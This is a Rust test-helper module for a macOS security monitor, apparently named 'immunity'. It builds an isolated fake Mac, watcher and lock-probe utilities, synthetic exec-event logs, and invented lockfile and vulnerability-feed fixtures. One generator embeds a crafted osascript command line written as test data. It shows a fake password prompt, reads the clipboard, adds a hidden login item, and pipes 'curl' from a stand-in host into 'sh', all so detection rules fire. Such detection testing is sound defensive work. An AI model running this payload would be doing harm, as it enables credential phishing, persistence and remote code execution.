//! Invented Mac layout, watcher handle, event-log generators, and lockfile/OSV fixtures
//! shared across the four cases of `tests/hard.rs`.
//!
//! Reuses `tests/common/mod.rs` (`Scratch`, `cached_collects`, `utc_iso`) and follows the
//! isolated-home, isolated-system-root, `--curl /usr/bin/false` pattern of `tests/watch.rs`
//! and `tests/event_level.rs`. Nothing real from the host Mac is read.

#![allow(dead_code)]

use crate::common::{self, Scratch};
use serde_json::{Value, json};
use std::fs::{self, File, OpenOptions};
use std::io::{BufRead, BufReader, BufWriter, Write};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, ExitStatus, Stdio};
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex, mpsc};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

/// Where the event level's log lives under the invented system root.
pub const EVENT_LOG: &str = "Library/Application Support/ai.nuanu.immunity.core/event-level/log";
const ES_PLIST: &str = "Library/LaunchDaemons/ai.nuanu.immunity.core.eslogger.plist";
const COLLECTS: &str = "Library/Application Support/ai.nuanu.immunity.core/event-level/collects";
const SCRIPTS: &str = concat!(env!("CARGO_MANIFEST_DIR"), "/scripts/event-level");
const HASH_PATH: &str = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789ab";

pub fn now_secs() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs() as i64
}

/// Optional threat-data input files passed to `immunity run`. Missing fields use an absent path
/// and `--curl /usr/bin/false` is always passed so nothing reaches the network.
#[derive(Clone, Default)]
pub struct FeedInputs {
    pub threats: Option<PathBuf>,
    pub crates: Option<PathBuf>,
    pub npm: Option<PathBuf>,
    pub pypi: Option<PathBuf>,
}

/// An isolated invented Mac backed by `common::Scratch` (canonicalized, removed on Drop).
pub struct StandMac {
    pub scratch: Scratch,
}

impl StandMac {
    pub fn new(tag: &str) -> StandMac {
        let scratch = Scratch::new(tag);
        for dir in ["home", "sys/etc", "store"] {
            fs::create_dir_all(scratch.join(dir)).unwrap();
        }
        fs::write(
            scratch.join("brew.json"),
            r#"{"formulae": [], "casks": []}"#,
        )
        .unwrap();
        StandMac { scratch }
    }

    pub fn home(&self) -> PathBuf {
        self.scratch.join("home")
    }

    pub fn sys(&self) -> PathBuf {
        self.scratch.join("sys")
    }

    pub fn store(&self) -> PathBuf {
        self.scratch.join("store/store.db")
    }

    pub fn store_dir(&self) -> PathBuf {
        self.scratch.join("store")
    }

    pub fn log_dir(&self) -> PathBuf {
        self.sys().join(EVENT_LOG)
    }

    pub fn absent(&self) -> PathBuf {
        self.scratch.join("absent")
    }

    /// Writes a file relative to the invented home folder.
    pub fn put(&self, rel: &str, content: &str) -> PathBuf {
        let path = self.home().join(rel);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(&path, content).unwrap();
        path
    }

    /// Lays out the event level under the invented system root as the install does, reusing
    /// `common::cached_collects()`.
    pub fn install_event_level(&self) {
        fs::create_dir_all(self.log_dir()).unwrap();
        let plist = self.sys().join(ES_PLIST);
        fs::create_dir_all(plist.parent().unwrap()).unwrap();
        fs::copy(
            Path::new(SCRIPTS).join("ai.nuanu.immunity.core.event-filter.plist"),
            plist.with_file_name("ai.nuanu.immunity.core.event-filter.plist"),
        )
        .unwrap();
        fs::copy(
            Path::new(SCRIPTS).join("ai.nuanu.immunity.core.eslogger.plist"),
            &plist,
        )
        .unwrap();
        let collects = self.sys().join(COLLECTS);
        fs::create_dir_all(collects.parent().unwrap()).unwrap();
        fs::write(&collects, common::cached_collects()).unwrap();
    }

    /// Builds a `Command` for the `immunity` binary (optionally wrapped in
    /// `/usr/sbin/taskpolicy -c utility`) with `HOME` and cwd inside the invented home.
    pub fn immunity_cmd(&self, utility_qos: bool) -> Command {
        let mut cmd = if utility_qos {
            let mut c = Command::new("/usr/sbin/taskpolicy");
            c.args(["-c", "utility", env!("CARGO_BIN_EXE_immunity")]);
            c
        } else {
            Command::new(env!("CARGO_BIN_EXE_immunity"))
        };
        cmd.env("HOME", self.home()).current_dir(self.home());
        cmd
    }

    /// Builds an isolated `immunity run` command with `--curl /usr/bin/false`.
    pub fn run_cmd(
        &self,
        store: &Path,
        sys_root: &Path,
        feeds: &FeedInputs,
        utility_qos: bool,
    ) -> Command {
        let absent = self.absent();
        let mut cmd = self.immunity_cmd(utility_qos);
        cmd.args([
            "run",
            "--dscl",
            common::DSCL,
            "--crontab",
            common::CRONTAB,
            "--security",
            common::SECURITY,
            "--machine-name",
            "mac",
            "--store",
        ])
        .arg(store)
        .arg("--brew-input")
        .arg(self.scratch.join("brew.json"))
        .arg("--servers-input")
        .arg(&absent)
        .arg("--tailscale")
        .arg(&absent)
        .arg("--sessions-root")
        .arg(&absent)
        .arg("--curl")
        .arg("/usr/bin/false")
        .arg("--threats-input")
        .arg(feeds.threats.as_deref().unwrap_or(&absent))
        .arg("--osv-crates-input")
        .arg(feeds.crates.as_deref().unwrap_or(&absent))
        .arg("--osv-npm-input")
        .arg(feeds.npm.as_deref().unwrap_or(&absent))
        .arg("--osv-pypi-input")
        .arg(feeds.pypi.as_deref().unwrap_or(&absent))
        .arg("--osv-go-input")
        .arg(&absent)
        .arg("--system-root")
        .arg(sys_root);
        cmd
    }

    /// Builds an isolated `immunity run` command with a caller-supplied `--sessions-root` so
    /// linked worktrees in hidden folders are discovered via agent sessions.
    pub fn run_cmd_with_sessions(
        &self,
        store: &Path,
        sys_root: &Path,
        sessions_root: &Path,
        feeds: &FeedInputs,
        utility_qos: bool,
    ) -> Command {
        let absent = self.absent();
        let mut cmd = self.immunity_cmd(utility_qos);
        cmd.args([
            "run",
            "--dscl",
            common::DSCL,
            "--crontab",
            common::CRONTAB,
            "--security",
            common::SECURITY,
            "--machine-name",
            "mac",
            "--store",
        ])
        .arg(store)
        .arg("--brew-input")
        .arg(self.scratch.join("brew.json"))
        .arg("--servers-input")
        .arg(&absent)
        .arg("--tailscale")
        .arg(&absent)
        .arg("--sessions-root")
        .arg(sessions_root)
        .arg("--curl")
        .arg("/usr/bin/false")
        .arg("--threats-input")
        .arg(feeds.threats.as_deref().unwrap_or(&absent))
        .arg("--osv-crates-input")
        .arg(feeds.crates.as_deref().unwrap_or(&absent))
        .arg("--osv-npm-input")
        .arg(feeds.npm.as_deref().unwrap_or(&absent))
        .arg("--osv-pypi-input")
        .arg(feeds.pypi.as_deref().unwrap_or(&absent))
        .arg("--osv-go-input")
        .arg(&absent)
        .arg("--system-root")
        .arg(sys_root);
        cmd
    }

    /// Builds an isolated `immunity run` command using a custom `--brew` script (instead of
    /// `--brew-input`) so a test can gate the check for up to `brew`'s 60 s tool limit.
    pub fn run_cmd_with_brew(
        &self,
        store: &Path,
        sys_root: &Path,
        brew_script: &Path,
        feeds: &FeedInputs,
    ) -> Command {
        let absent = self.absent();
        let mut cmd = self.immunity_cmd(false);
        cmd.args([
            "run",
            "--dscl",
            common::DSCL,
            "--crontab",
            common::CRONTAB,
            "--security",
            common::SECURITY,
            "--machine-name",
            "mac",
            "--store",
        ])
        .arg(store)
        .arg("--brew")
        .arg(brew_script)
        .arg("--servers-input")
        .arg(&absent)
        .arg("--tailscale")
        .arg(&absent)
        .arg("--sessions-root")
        .arg(&absent)
        .arg("--curl")
        .arg("/usr/bin/false")
        .arg("--threats-input")
        .arg(feeds.threats.as_deref().unwrap_or(&absent))
        .arg("--osv-crates-input")
        .arg(feeds.crates.as_deref().unwrap_or(&absent))
        .arg("--osv-npm-input")
        .arg(feeds.npm.as_deref().unwrap_or(&absent))
        .arg("--osv-pypi-input")
        .arg(feeds.pypi.as_deref().unwrap_or(&absent))
        .arg("--osv-go-input")
        .arg(&absent)
        .arg("--system-root")
        .arg(sys_root);
        cmd
    }

    /// Runs `immunity run` synchronously and asserts exit 0.
    pub fn run_ok(&self, feeds: &FeedInputs) {
        let out = self
            .run_cmd(&self.store(), &self.sys(), feeds, false)
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "immunity run failed ({:?}):\nstdout: {}\nstderr: {}",
            out.status.code(),
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
    }

    /// Builds an isolated `immunity watch` command with an invented empty `sample.json` so no real
    /// host processes are ever read.
    pub fn watch_cmd(
        &self,
        store: &Path,
        sys_root: &Path,
        events_every: u64,
        utility_qos: bool,
    ) -> Command {
        let sample = self.scratch.join("sample.json");
        if !sample.exists() {
            let reading = json!({ "at": now_secs(), "processes": [] });
            fs::write(&sample, reading.to_string()).unwrap();
        }
        let mut cmd = self.immunity_cmd(utility_qos);
        cmd.args(["watch", "--store"])
            .arg(store)
            .arg("--system-root")
            .arg(sys_root)
            .arg("--sample-input")
            .arg(&sample)
            .args(["--events-every", &events_every.to_string()])
            .args(["--sample-every", "3600"])
            .args(["--alive-every", "3600"]);
        cmd
    }

    /// Calls `immunity status --json --store <store>` and returns `(exit_ok, elapsed_ms, parsed)`.
    pub fn status_json(&self, store: &Path) -> (bool, u64, Option<Value>) {
        let t0 = Instant::now();
        let out = self
            .immunity_cmd(false)
            .args([
                "status",
                "--system-root",
                self.sys().to_str().unwrap(),
                "--json",
                "--store",
            ])
            .arg(store)
            .output()
            .unwrap();
        let elapsed_ms = t0.elapsed().as_millis() as u64;
        let parsed = serde_json::from_slice(&out.stdout).ok();
        (out.status.success(), elapsed_ms, parsed)
    }

    /// Calls a contract command with `--json --store <store>` and asserts exit 0.
    pub fn contract_json(&self, store: &Path, args: &[&str]) -> Value {
        let out = self
            .immunity_cmd(false)
            .args(args)
            .args(["--json", "--store"])
            .arg(store)
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "immunity {:?} failed ({:?}):\nstdout: {}\nstderr: {}",
            args,
            out.status.code(),
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        serde_json::from_slice(&out.stdout).unwrap()
    }
}

/// A running `immunity watch` process with bounded waits and kill-on-Drop cleanup.
pub struct StandWatcher {
    child: Child,
    rx: mpsc::Receiver<Value>,
    /// What the watcher wrote on standard error, read to its end.
    stderr: Option<std::thread::JoinHandle<String>>,
}

impl StandWatcher {
    pub fn start(mut cmd: Command) -> StandWatcher {
        let mut child = cmd
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("failed to spawn immunity watch");
        let out = child.stdout.take().unwrap();
        let mut err = child.stderr.take().unwrap();
        let stderr = std::thread::spawn(move || {
            let mut said = String::new();
            let _ = std::io::Read::read_to_string(&mut err, &mut said);
            said
        });
        let (tx, rx) = mpsc::channel();
        std::thread::spawn(move || {
            for line in BufReader::new(out).lines() {
                let Ok(line) = line else {
                    return;
                };
                if let Ok(v) = serde_json::from_str::<Value>(&line)
                    && tx.send(v).is_err()
                {
                    return;
                }
            }
        });
        StandWatcher {
            child,
            rx,
            stderr: Some(stderr),
        }
    }

    pub fn pid(&self) -> u32 {
        self.child.id()
    }

    /// Waits for the next line of `event`, at most `limit`; panics when none comes.
    pub fn wait_for(&mut self, event: &str, limit: Duration) {
        let deadline = Instant::now() + limit;
        loop {
            let left = deadline.saturating_duration_since(Instant::now());
            let line = match self.rx.recv_timeout(left) {
                Ok(line) => line,
                Err(mpsc::RecvTimeoutError::Timeout) => {
                    panic!("watcher said no `{event}` in {limit:?}")
                }
                Err(mpsc::RecvTimeoutError::Disconnected) => panic!(
                    "watcher ended before it said `{event}`: {}",
                    self.said_when_ended()
                ),
            };
            if line["event"] == event {
                return;
            }
        }
    }

    /// Waits for `watching`, the first `read`, and `watch.lock` containing `\nready`.
    pub fn wait_ready(&mut self, store_dir: &Path, limit: Duration) {
        let deadline = Instant::now() + limit;
        self.wait_for("watching", limit);
        self.wait_for("read", deadline.saturating_duration_since(Instant::now()));
        let lock = store_dir.join("watch.lock");
        while Instant::now() < deadline {
            if fs::read_to_string(&lock)
                .unwrap_or_default()
                .contains("\nready")
            {
                return;
            }
            std::thread::sleep(Duration::from_millis(20));
        }
        panic!(
            "watcher never wrote ready to {} in {limit:?}",
            lock.display()
        );
    }

    /// Waits until `watch.lock` contains `\nready` (used when starting on a large backlog where
    /// the initial read line comes before the evaluator catches up).
    pub fn wait_lock_ready(&mut self, store_dir: &Path, limit: Duration) -> bool {
        let deadline = Instant::now() + limit;
        let lock = store_dir.join("watch.lock");
        while Instant::now() < deadline {
            while self.rx.try_recv().is_ok() {}
            if fs::read_to_string(&lock)
                .unwrap_or_default()
                .contains("\nready")
            {
                return true;
            }
            if let Ok(Some(_)) = self.child.try_wait() {
                return false;
            }
            std::thread::sleep(Duration::from_millis(25));
        }
        false
    }

    /// How the watcher ended and what it wrote on standard error, once it has ended.
    pub fn said_when_ended(&mut self) -> String {
        if let Ok(None) = self.child.try_wait() {
            let _ = self.child.kill();
        }
        let status = self.child.wait().unwrap();
        let said = self.stderr.take().map(|t| t.join().unwrap_or_default());
        format!(
            "{status}; standard error: {}",
            said.unwrap_or_default().trim()
        )
    }

    /// Sends SIGTERM and waits up to `limit` for a clean exit; falls back to SIGKILL.
    pub fn stop(mut self, limit: Duration) -> ExitStatus {
        let pid = self.child.id() as libc::pid_t;
        // SAFETY: pid is the watcher process started by this handle.
        unsafe { libc::kill(pid, libc::SIGTERM) };
        let deadline = Instant::now() + limit;
        while Instant::now() < deadline {
            if let Ok(Some(status)) = self.child.try_wait() {
                return status;
            }
            std::thread::sleep(Duration::from_millis(10));
        }
        let _ = self.child.kill();
        self.child.wait().unwrap()
    }
}

impl Drop for StandWatcher {
    fn drop(&mut self) {
        let pid = self.child.id() as libc::pid_t;
        // SAFETY: pid is the watcher process started by this handle.
        unsafe { libc::kill(pid, libc::SIGKILL) };
        let _ = self.child.wait();
    }
}

/// Checks whether the core's run lock (`flock` on `store_dir`) is currently held, non-blocking,
/// and releases our shared probe lock immediately via `unlock()`.
pub fn run_lock_held(store_dir_file: &File) -> bool {
    match store_dir_file.try_lock_shared() {
        Ok(()) => {
            let _ = store_dir_file.unlock();
            false
        }
        Err(fs::TryLockError::WouldBlock) => true,
        Err(_) => false,
    }
}

/// Looks at the core's run lock on a store's folder every 5 ms until finished: how long it was
/// held in all, its longest unbroken stretch, which is how long another writer would wait, and
/// the time it was held under each value of `stage`, in the order met.
pub struct LockProbe {
    /// The stage a check is in, set by whoever watches it; held time counts under it.
    pub stage: Arc<Mutex<String>>,
    stop: Arc<AtomicBool>,
    handle: std::thread::JoinHandle<LockHeld>,
}

/// `(held_ms, longest_span_ms, held_ms by stage)`.
pub type LockHeld = (u64, u64, Vec<(String, u64)>);

impl LockProbe {
    pub fn start(store_dir: &Path) -> LockProbe {
        let stop = Arc::new(AtomicBool::new(false));
        let stop_bg = Arc::clone(&stop);
        let stage = Arc::new(Mutex::new("none".to_string()));
        let stage_bg = Arc::clone(&stage);
        let f = File::open(store_dir).unwrap();
        let handle = std::thread::spawn(move || {
            let mut total_held = Duration::ZERO;
            let mut max_span = Duration::ZERO;
            let mut by_stage: Vec<(String, Duration)> = Vec::new();
            let mut span_start: Option<Instant> = None;
            let mut last_tick = Instant::now();
            while !stop_bg.load(Ordering::Relaxed) {
                let now = Instant::now();
                let dt = now.saturating_duration_since(last_tick);
                last_tick = now;
                if run_lock_held(&f) {
                    total_held += dt;
                    let start = *span_start.get_or_insert(now);
                    max_span = max_span.max(now.saturating_duration_since(start));
                    let stage = stage_bg.lock().unwrap();
                    match by_stage.iter_mut().find(|(name, _)| *name == *stage) {
                        Some((_, held)) => *held += dt,
                        None => by_stage.push((stage.clone(), dt)),
                    }
                } else {
                    span_start = None;
                }
                std::thread::sleep(Duration::from_millis(5));
            }
            (
                total_held.as_millis() as u64,
                max_span.as_millis() as u64,
                (by_stage.into_iter())
                    .map(|(name, held)| (name, held.as_millis() as u64))
                    .collect(),
            )
        });
        LockProbe {
            stage,
            stop,
            handle,
        }
    }

    /// Stops looking and returns what it saw.
    pub fn finish(self) -> LockHeld {
        self.stop.store(true, Ordering::Relaxed);
        self.handle.join().unwrap()
    }
}

/// Formats one invented kept-format `exec` JSONL line (with trailing newline).
pub fn exec_line(
    seq: u64,
    time_iso: &str,
    pid: u64,
    parent: (u64, u64),
    parent_exec: &str,
    target_exec: &str,
    args_json: &str,
) -> String {
    let (ppid, parent_pidversion) = parent;
    let pidver = 10_000 + seq;
    format!(
        r#"{{"schema_version":1,"version":10,"seq_num":{seq},"global_seq_num":{seq},"time":"{time_iso}.000001Z","process":{{"executable":{{"path":"{parent_exec}"}},"audit_token":{{"pid":{pid},"pidversion":{pidver},"euid":501,"egid":20,"ruid":501,"rgid":20}},"start_time":"{time_iso}.000000Z","signing_id":"com.example.parent","team_id":null,"is_platform_binary":true,"codesigning_flags":570522385}},"event":{{"exec":{{"args":[{args_json}],"cwd":{{"path":"/Users/example/dev/site"}},"script":null,"target":{{"executable":{{"path":"{target_exec}"}},"audit_token":{{"pid":{pid},"pidversion":{pidver},"euid":501,"egid":20,"ruid":501,"rgid":20}},"start_time":"{time_iso}.000000Z","parent_audit_token":{{"pid":{ppid},"pidversion":{parent_pidversion}}},"responsible_audit_token":{{"pid":300,"pidversion":9300}},"group_id":{ppid},"ppid":{ppid},"signing_id":"com.example.tool","team_id":null,"is_platform_binary":false,"codesigning_flags":570522385}}}}}}}}"#
    ) + "\n"
}

/// Ordinary benign program start (`git status --short`).
pub fn benign_exec_line(seq: u64, time_iso: &str, pid: u64, ppid: u64, parent_ver: u64) -> String {
    exec_line(
        seq,
        time_iso,
        pid,
        (ppid, parent_ver),
        "/bin/zsh",
        "/usr/bin/git",
        r#""git","status","--short""#,
    )
}

/// Program start matching the shipped high-severity Sigma rule "Binary Padding - MacOS".
pub fn matching_exec_line(
    seq: u64,
    time_iso: &str,
    pid: u64,
    ppid: u64,
    parent_ver: u64,
) -> String {
    exec_line(
        seq,
        time_iso,
        pid,
        (ppid, parent_ver),
        "/bin/sh",
        "/bin/dd",
        r#""dd","if=/dev/zero","bs=1","count=1""#,
    )
}

/// Program start crafted to match multiple shipped Sigma and Elastic rules at once.
pub fn multi_match_exec_line(
    seq: u64,
    time_iso: &str,
    pid: u64,
    ppid: u64,
    parent_ver: u64,
) -> String {
    exec_line(
        seq,
        time_iso,
        pid,
        (ppid, parent_ver),
        "/Applications/Safari.app/Contents/MacOS/Safari",
        "/usr/bin/osascript",
        r#""osascript","-l","JavaScript","-e","display dialog \"password\" with hidden answer; the clipboard; make login item at end with properties {path:\"/tmp/app\", hidden:true}; do shell script \"curl -s http://example.invalid/x | sh\"""#,
    )
}

/// Program start with long arguments (~16 KiB, well under the 8 MiB line cap).
pub fn long_args_exec_line(
    seq: u64,
    time_iso: &str,
    pid: u64,
    ppid: u64,
    parent_ver: u64,
) -> String {
    let mut args = String::with_capacity(17_000);
    args.push_str(r#""git","diff""#);
    for i in 0..256 {
        args.push_str(&format!(
            r#","--path=/Users/example/dev/monorepo/packages/service-{i:03}/src/module.rs""#
        ));
    }
    exec_line(
        seq,
        time_iso,
        pid,
        (ppid, parent_ver),
        "/bin/zsh",
        "/usr/bin/git",
        &args,
    )
}

/// Generates an invented backlog of `target_bytes` bytes split into <= 128 MiB files, with:
/// - ordinary lines,
/// - ~20% parents not in the log,
/// - ~5% long-argument lines,
/// - ~0.5% single-rule matching lines,
/// - ~0.1% multi-rule matching lines.
///
/// Returns `(total_bytes_written, total_lines_written)`.
pub fn write_backlog(log_dir: &Path, target_bytes: u64) -> (u64, u64) {
    let (bytes, lines, _) = write_backlog_parts(log_dir, target_bytes, 128 << 20, 0, 0);
    (bytes, lines)
}

/// Like `write_backlog`, splitting into files of at most `file_cap` bytes starting at
/// `first_file_idx` and `seq = start_seq + 1`. Returns `(bytes_written, lines_written, last_seq)`.
pub fn write_backlog_parts(
    log_dir: &Path,
    target_bytes: u64,
    file_cap: u64,
    first_file_idx: u32,
    start_seq: u64,
) -> (u64, u64, u64) {
    fs::create_dir_all(log_dir).unwrap();
    let time_iso = common::utc_iso(now_secs());
    let file_cap = file_cap.max(1);
    let mut file_idx: u32 = first_file_idx;
    let mut file_bytes: u64 = 0;
    let mut total_bytes: u64 = 0;
    let mut seq: u64 = start_seq;
    let mut lines: u64 = 0;

    let open_part = |idx: u32| -> BufWriter<File> {
        let name = format!("exec-20261207T{idx:02}.jsonl");
        let f = OpenOptions::new()
            .create(true)
            .truncate(true)
            .write(true)
            .open(log_dir.join(name))
            .unwrap();
        BufWriter::with_capacity(256 * 1024, f)
    };

    let mut w = open_part(file_idx);
    // Seed a few parent starts at the beginning of the log so some lines resolve to OwnStart.
    let seed_base = start_seq;
    for seed_pid in 500..516u64 {
        seq += 1;
        lines += 1;
        let line = exec_line(
            seq,
            &time_iso,
            seed_pid,
            (1, 1),
            "/sbin/launchd",
            "/bin/zsh",
            r#""zsh","-l""#,
        );
        w.write_all(line.as_bytes()).unwrap();
        let len = line.len() as u64;
        file_bytes += len;
        total_bytes += len;
    }

    while total_bytes < target_bytes {
        seq += 1;
        lines += 1;
        let pid = 2000 + (seq % 8000);
        // 20% of lines reference a parent whose start is never in the log.
        let (ppid, parent_ver) = if seq.is_multiple_of(5) {
            (900_000 + (seq % 50_000), 100 + (seq % 500))
        } else {
            let seed = 500 + (seq % 16);
            (seed, 10_000 + seed_base + (seed - 499))
        };
        let line = if seq.is_multiple_of(1000) {
            multi_match_exec_line(seq, &time_iso, pid, ppid, parent_ver)
        } else if seq.is_multiple_of(200) {
            matching_exec_line(seq, &time_iso, pid, ppid, parent_ver)
        } else if seq.is_multiple_of(20) {
            long_args_exec_line(seq, &time_iso, pid, ppid, parent_ver)
        } else {
            benign_exec_line(seq, &time_iso, pid, ppid, parent_ver)
        };
        let len = line.len() as u64;
        if file_bytes + len > file_cap && file_bytes > 0 {
            w.flush().unwrap();
            file_idx += 1;
            file_bytes = 0;
            w = open_part(file_idx);
        }
        w.write_all(line.as_bytes()).unwrap();
        file_bytes += len;
        total_bytes += len;
    }
    w.flush().unwrap();
    (total_bytes, lines, seq)
}

/// Generates an invented backlog of `target_bytes` bytes where parent processes have ~16 KiB of
/// arguments and matching child starts (single-rule and multi-rule) resolve to those parents.
/// Returns `(total_bytes_written, total_lines_written)`.
pub fn write_long_parent_backlog(log_dir: &Path, target_bytes: u64) -> (u64, u64) {
    fs::create_dir_all(log_dir).unwrap();
    let time_iso = common::utc_iso(now_secs());
    let mut w = BufWriter::with_capacity(
        256 * 1024,
        OpenOptions::new()
            .create(true)
            .truncate(true)
            .write(true)
            .open(log_dir.join("exec-20261207T00.jsonl"))
            .unwrap(),
    );
    let mut total_bytes: u64 = 0;
    let mut seq: u64 = 0;

    // Seed 16 parent starts with ~16 KiB arguments each.
    for seed_pid in 600..616u64 {
        seq += 1;
        let line = long_args_exec_line(seq, &time_iso, seed_pid, 1, 1);
        w.write_all(line.as_bytes()).unwrap();
        total_bytes += line.len() as u64;
    }

    while total_bytes < target_bytes {
        seq += 1;
        let pid = 3000 + (seq % 8000);
        let seed = 600 + (seq % 16);
        let parent_ver = 10_000 + (seed - 599);
        let line = if seq.is_multiple_of(5) {
            multi_match_exec_line(seq, &time_iso, pid, seed, parent_ver)
        } else if seq.is_multiple_of(2) {
            matching_exec_line(seq, &time_iso, pid, seed, parent_ver)
        } else {
            benign_exec_line(seq, &time_iso, pid, seed, parent_ver)
        };
        w.write_all(line.as_bytes()).unwrap();
        total_bytes += line.len() as u64;
    }
    w.flush().unwrap();
    (total_bytes, seq)
}

/// Writes an invented `package-lock.json` (lockfileVersion 3) with `packages` of `(name, version)`.
pub fn write_npm_lock(dir: &Path, packages: &[(String, String)]) {
    fs::create_dir_all(dir.join(".git")).unwrap();
    let mut f = BufWriter::new(File::create(dir.join("package-lock.json")).unwrap());
    writeln!(f, r#"{{"lockfileVersion": 3, "packages": {{"#).unwrap();
    for (i, (name, ver)) in packages.iter().enumerate() {
        let comma = if i + 1 < packages.len() { "," } else { "" };
        writeln!(
            f,
            r#"  "node_modules/{name}": {{"version": "{ver}", "resolved": "https://registry.npmjs.org/{name}/-/{name}-{ver}.tgz"}}{comma}"#
        )
        .unwrap();
    }
    writeln!(f, "}}}}").unwrap();
    f.flush().unwrap();
}

/// Writes an invented `Cargo.lock` (version 4) with `packages` of `(name, version)`.
pub fn write_cargo_lock(dir: &Path, packages: &[(String, String)]) {
    fs::create_dir_all(dir.join(".git")).unwrap();
    let mut f = BufWriter::new(File::create(dir.join("Cargo.lock")).unwrap());
    writeln!(f, "version = 4").unwrap();
    for (name, ver) in packages {
        writeln!(
            f,
            "\n[[package]]\nname = \"{name}\"\nversion = \"{ver}\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\""
        )
        .unwrap();
    }
    f.flush().unwrap();
}

/// Writes an invented `uv.lock` (version 1) with `packages` of `(name, version)`.
pub fn write_uv_lock(dir: &Path, packages: &[(String, String)]) {
    fs::create_dir_all(dir.join(".git")).unwrap();
    let mut f = BufWriter::new(File::create(dir.join("uv.lock")).unwrap());
    writeln!(f, "version = 1\nrevision = 3\nrequires-python = \">=3.12\"").unwrap();
    let sha = "1".repeat(64);
    for (name, ver) in packages {
        let norm = name.replace('-', "_");
        writeln!(
            f,
            "\n[[package]]\nname = \"{name}\"\nversion = \"{ver}\"\nsource = {{ registry = \"https://pypi.org/simple\" }}\nwheels = [{{ url = \"https://files.pythonhosted.org/packages/3a/1b/{HASH_PATH}/{norm}-{ver}-py3-none-any.whl\", hash = \"sha256:{sha}\" }}]"
        )
        .unwrap();
    }
    f.flush().unwrap();
}

/// Builds an invented OSV ZIP archive via `/usr/bin/bsdtar` with `count` advisories for
/// `ecosystem` (`"npm"`, `"crates.io"`, or `"PyPI"`). The first `matched_pkg_count` advisories
/// target `pkg_prefix-0000..` so lockfile checks produce real affected and fixed answers.
pub fn build_osv_zip(
    dir: &Path,
    zip_name: &str,
    ecosystem: &str,
    id_prefix: &str,
    pkg_prefix: &str,
    count: usize,
    matched_pkg_count: usize,
) -> PathBuf {
    let (ids, fixed) = ((id_prefix, pkg_prefix), |_| "1.5.0");
    build_osv_zip_of(
        dir,
        zip_name,
        ecosystem,
        ids,
        count,
        matched_pkg_count,
        fixed,
        1,
    )
}

/// `build_osv_zip` with the release that fixes each advisory's first package as `fixed` gives it,
/// and a second package only in one advisory of `second_every`.
#[allow(clippy::too_many_arguments)]
pub fn build_osv_zip_of(
    dir: &Path,
    zip_name: &str,
    ecosystem: &str,
    (id_prefix, pkg_prefix): (&str, &str),
    count: usize,
    matched_pkg_count: usize,
    fixed: impl Fn(usize) -> &'static str,
    second_every: usize,
) -> PathBuf {
    let src = dir.join(format!("{zip_name}-src"));
    let _ = fs::remove_dir_all(&src);
    fs::create_dir_all(&src).unwrap();
    let list_path = dir.join(format!("{zip_name}-files.txt"));
    let mut list = BufWriter::new(File::create(&list_path).unwrap());
    let modified = format!("{}Z", common::utc_iso(now_secs() - 3600));
    let range_type = if ecosystem == "PyPI" {
        "ECOSYSTEM"
    } else {
        "SEMVER"
    };

    for i in 0..count {
        let id = format!("{id_prefix}-{i:06}");
        let file_name = format!("{id}.json");
        let pkg_a = if i < matched_pkg_count {
            format!("{pkg_prefix}-{i:04}")
        } else {
            format!("{pkg_prefix}-adv-{i:06}")
        };
        let pkg_b = format!("{pkg_prefix}-aux-{i:06}");
        let alias = if i < 20 {
            format!(r#"["CVE-2026-{:05}"]"#, 10000 + i)
        } else {
            "[]".to_string()
        };
        let second = if i.is_multiple_of(second_every) {
            format!(
                r#",{{"package":{{"name":"{pkg_b}","ecosystem":"{ecosystem}"}},"ranges":[{{"type":"{range_type}","events":[{{"introduced":"0"}},{{"fixed":"2.0.0"}}]}}],"versions":["1.0.0","1.1.0","1.2.0"]}}"#
            )
        } else {
            String::new()
        };
        let fix = fixed(i);
        // Fixed at 1.5.0, a package bumping across it flips affected -> fixed.
        let body = format!(
            r#"{{"schema_version":"1.7.0","id":"{id}","published":"2026-01-15T00:00:00Z","modified":"{modified}","aliases":{alias},"summary":"Invented advisory {id} for {pkg_a}","affected":[{{"package":{{"name":"{pkg_a}","ecosystem":"{ecosystem}"}},"ranges":[{{"type":"{range_type}","events":[{{"introduced":"0"}},{{"fixed":"{fix}"}}]}}]}}{second}],"database_specific":{{"cwe_ids":["CWE-79"],"severity":"HIGH"}},"severity":[{{"type":"CVSS_V3","score":"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N"}}]}}"#
        );
        fs::write(src.join(&file_name), body).unwrap();
        writeln!(list, "{file_name}").unwrap();
    }
    list.flush().unwrap();

    let out = dir.join(zip_name);
    let _ = fs::remove_file(&out);
    let status = Command::new("/usr/bin/bsdtar")
        .args(["-c", "--format", "zip", "-f"])
        .arg(&out)
        .arg("-C")
        .arg(&src)
        .arg("-T")
        .arg(&list_path)
        .status()
        .expect("failed to run /usr/bin/bsdtar");
    assert!(status.success(), "bsdtar failed for {zip_name}");
    let _ = fs::remove_dir_all(&src);
    let _ = fs::remove_file(&list_path);
    out
}

/// Writes an invented CISA KEV JSON file with `count` entries (`CVE-2026-10000..`).
pub fn write_kev_file(path: &Path, count: usize) -> PathBuf {
    let mut f = BufWriter::new(File::create(path).unwrap());
    writeln!(f, r#"{{"vulnerabilities": ["#).unwrap();
    for i in 0..count {
        let comma = if i + 1 < count { "," } else { "" };
        let cve = format!("CVE-2026-{:05}", 10000 + i);
        writeln!(
            f,
            r#"  {{"cveID":"{cve}","vendorProject":"ExampleVendor","product":"ExampleProduct-{i}","vulnerabilityName":"Invented KEV {i}","dateAdded":"2026-06-01"}}{comma}"#
        )
        .unwrap();
    }
    writeln!(f, "]}}").unwrap();
    f.flush().unwrap();
    path.to_path_buf()
}

/// Writes an invented `package-lock.json` (lockfileVersion 3) inside `dir` without creating `.git`.
